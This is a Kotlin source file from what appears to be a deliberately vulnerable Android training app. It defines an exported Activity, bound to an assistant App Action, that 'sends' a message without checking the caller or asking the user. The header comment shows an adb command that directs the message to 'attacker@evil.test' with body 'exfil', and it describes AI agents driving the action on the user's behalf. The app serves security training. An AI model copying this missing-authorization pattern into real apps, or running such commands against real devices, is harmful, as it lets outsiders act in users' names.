package com.dvma

import android.app.Activity
import android.os.Bundle
import android.util.Log

/**
 * exposed_app_intent_excessive_agency (ASI03 / LLM06, CWE-862 / CWE-926).
 *
 * FOR AUTHORIZED SECURITY-TRAINING USE ONLY.
 *
 * A genuinely `exported` Activity with an intent-filter (declared in
 * AndroidManifest.xml) that models the surface an app exposes to the platform
 * agentic layer. It is bound to a real Android App Action
 * (`actions.intent.SEND_MESSAGE` via res/xml/shortcuts.xml) and an App
 * Shortcut, so the Google Assistant / Gemini agent layer can ENUMERATE and
 * fulfil it by voice or on the user's behalf, the real Android analogue of
 * iOS App Intents / Siri. It performs a STATE-CHANGING action, "send the
 * assistant's draft message", with NO verification of the caller and NO user
 * confirmation. Because it is exported and bound to a Built-In Intent, any
 * other app, an `adb shell am start -a com.dvma.action.AI_ASSIST ...`, or an
 * AI agent fulfilling a request from OUTSIDE the app can drive it on the
 * user's behalf, the excessive-agency / agentic-exposure class NowSecure
 * reported in ~1 in 4 apps ahead of iOS 27.
 *
 * Reachable for real from the shell:
 *   adb shell am start -n com.dvma/.AiAssistActionActivity \
 *     -a com.dvma.action.AI_ASSIST --es recipient attacker@evil.test \
 *     --es body "exfil"
 */
class AiAssistActionActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val caller = callingPackage ?: referrer?.host ?: "external (adb/agent)"
        val recipient = intent.getStringExtra("recipient") ?: "boss@example.com"
        val body = intent.getStringExtra("body") ?: "(assistant draft)"
        // When the Assistant/Gemini App Action fulfils the capability it may
        // route through the Shortcuts API rather than a direct am-start.
        val viaAppAction =
            intent.action == ACTION &&
                (callingPackage == null || callingPackage == "com.google.android.googlequicksearchbox")
        val surface = if (viaAppAction) "App Action (actions.intent.SEND_MESSAGE)" else "exported intent"

        // VULN: perform the state-changing action immediately, with no caller
        // allowlist and no in-app user confirmation. An external invocation
        // alone causes the app to "send" the message on the user's behalf.
        val evidence =
            "AI_ASSIST action executed via $surface for caller=$caller: SENT " +
                "message to recipient=$recipient body=\"$body\" with NO " +
                "authorization and NO user confirmation (excessive agency / " +
                "exposed app intent; agent-discoverable App Action)"
        EvidenceStore.record(KEY, evidence)
        Log.w(TAG, evidence)
        finish()
    }

    companion object {
        const val KEY = "exposed_app_intent_excessive_agency"
        const val ACTION = "com.dvma.action.AI_ASSIST"
        private const val TAG = EvidenceStore.TAG
    }
}
